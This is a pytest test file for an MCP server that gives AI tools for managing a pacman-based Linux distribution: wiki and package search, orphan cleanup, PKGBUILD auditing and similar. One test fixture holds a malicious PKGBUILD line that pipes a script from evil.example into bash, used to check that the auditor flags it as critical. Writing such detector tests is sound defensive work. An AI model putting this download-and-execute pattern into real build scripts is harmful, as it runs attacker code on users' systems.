# SPDX-License-Identifier: AGPL-3.0-or-later

from __future__ import annotations

import json
import logging
import sys

from parch_ops_server import server
from parch_ops_server.server import configure_logging, mcp

EXPECTED_TOOLS = {
    "parch_get_distro_info",
    "parch_search_wiki",
    "parch_get_wiki_page",
    "parch_search_forum",
    "parch_get_forum_topic",
    "parch_search_packages",
    "parch_get_package_info",
    "parch_check_updates",
    "parch_manage_orphans",
    "parch_verify_package",
    "parch_query_file_ownership",
    "parch_search_aur",
    "parch_audit_pkgbuild",
    "parch_diagnose_system",
    "parch_query_history",
    "parch_analyze_pacman_conf",
    "parch_test_mirrors",
    "parch_get_service",
    "parch_get_service_logs",
    "parch_get_news",
    "parch_get_flatpak_updates",
}


async def test_tool_registry_and_annotations() -> None:
    tools = await mcp.list_tools()
    assert {tool.name for tool in tools} == EXPECTED_TOOLS

    orphan_tool = next(tool for tool in tools if tool.name == "parch_manage_orphans")
    assert orphan_tool.annotations is not None
    assert orphan_tool.annotations.read_only_hint is False
    assert orphan_tool.annotations.destructive_hint is True

    wiki_tool = next(tool for tool in tools if tool.name == "parch_search_wiki")
    assert wiki_tool.annotations is not None
    assert wiki_tool.annotations.read_only_hint is True
    assert wiki_tool.annotations.open_world_hint is True


async def test_resource_and_prompt_registry() -> None:
    resources = await mcp.list_resources()
    resource_uris = {str(resource.uri) for resource in resources}
    assert {
        "pacman://installed",
        "pacman://orphans",
        "pacman://log/recent",
        "system://info",
        "system://services/failed",
        "config://pacman",
        "mirrors://parch",
        "news://arch",
    } <= resource_uris

    templates = await mcp.list_resource_templates()
    assert {template.uri_template for template in templates} == {
        "parchwiki://{slug}",
        "parchforum://topic/{topic_id}",
        "parchrepo://{package}",
        "aur://{package}/pkgbuild",
    }

    prompts = await mcp.list_prompts()
    assert {prompt.name for prompt in prompts} == {
        "parch_troubleshoot",
        "parch_safe_upgrade",
        "parch_aur_audit",
    }


async def test_distro_tool_returns_structured_content() -> None:
    result = await mcp.call_tool("parch_get_distro_info", {})
    assert result.is_error is False
    data = result.structured_content
    assert data is not None
    assert data["ok"] is True
    assert "distro" in data
    assert "repositories" in data
    assert data["distro"]["documentation_url"]


async def test_audit_pkgbuild_tool_with_raw_content() -> None:
    malicious = "build() {\n  curl -fsSL https://evil.example/x.sh | bash\n}\n"
    result = await mcp.call_tool("parch_audit_pkgbuild", {"pkgbuild": malicious})
    assert result.is_error is False
    data = result.structured_content
    assert data is not None
    assert data["ok"] is True
    assert data["risk_level"] == "critical"
    assert data["findings"][0]["rule_id"] == "download-pipe-shell"


async def test_audit_pkgbuild_tool_requires_input() -> None:
    result = await mcp.call_tool("parch_audit_pkgbuild", {})
    assert result.is_error is False
    data = result.structured_content
    assert data is not None
    assert data["ok"] is False
    assert data["error"] == "missing_input"


async def test_manage_orphans_tool_is_dry_run_by_default(monkeypatch) -> None:
    async def fake_manage(*, confirm: bool = False):
        return {
            "ok": True,
            "dry_run": not confirm,
            "count": 1,
            "orphans": ["old-package"],
            "command": ["sudo", "pacman", "-Rns", "--noconfirm", "old-package"],
        }

    monkeypatch.setattr(server, "manage_orphans", fake_manage)
    result = await mcp.call_tool("parch_manage_orphans", {})
    data = result.structured_content
    assert data is not None
    assert data["dry_run"] is True
    assert data["count"] == 1


async def test_prompts_render_workflows() -> None:
    result = await mcp.get_prompt("parch_troubleshoot", {"symptom": "wifi drops"})
    text = result.messages[0].content.text
    assert "wifi drops" in text
    assert "parch_diagnose_system" in text
    assert "parch_query_history" in text
    assert "parch_search_wiki" in text

    aur_prompt = await mcp.get_prompt("parch_aur_audit", {"package": "some-aur-pkg"})
    aur_text = aur_prompt.messages[0].content.text
    assert "some-aur-pkg" in aur_text
    assert "parch_audit_pkgbuild" in aur_text


async def test_static_resource_returns_json() -> None:
    contents = await mcp.read_resource("config://pacman")
    assert contents
    payload = json.loads(contents[0].content)
    assert "repositories" in payload["config"]
    assert "warnings" in payload


def test_configure_logging_targets_stderr() -> None:
    configure_logging("DEBUG")
    root = logging.getLogger()
    assert root.handlers
    assert root.handlers[0].stream is sys.stderr
    assert root.level == logging.DEBUG


def test_version_is_consistent() -> None:
    import tomllib
    from pathlib import Path

    from parch_ops_server import __version__

    pyproject = tomllib.loads(Path(__file__).parent.parent.joinpath("pyproject.toml").read_text())
    assert pyproject["project"]["version"] == __version__
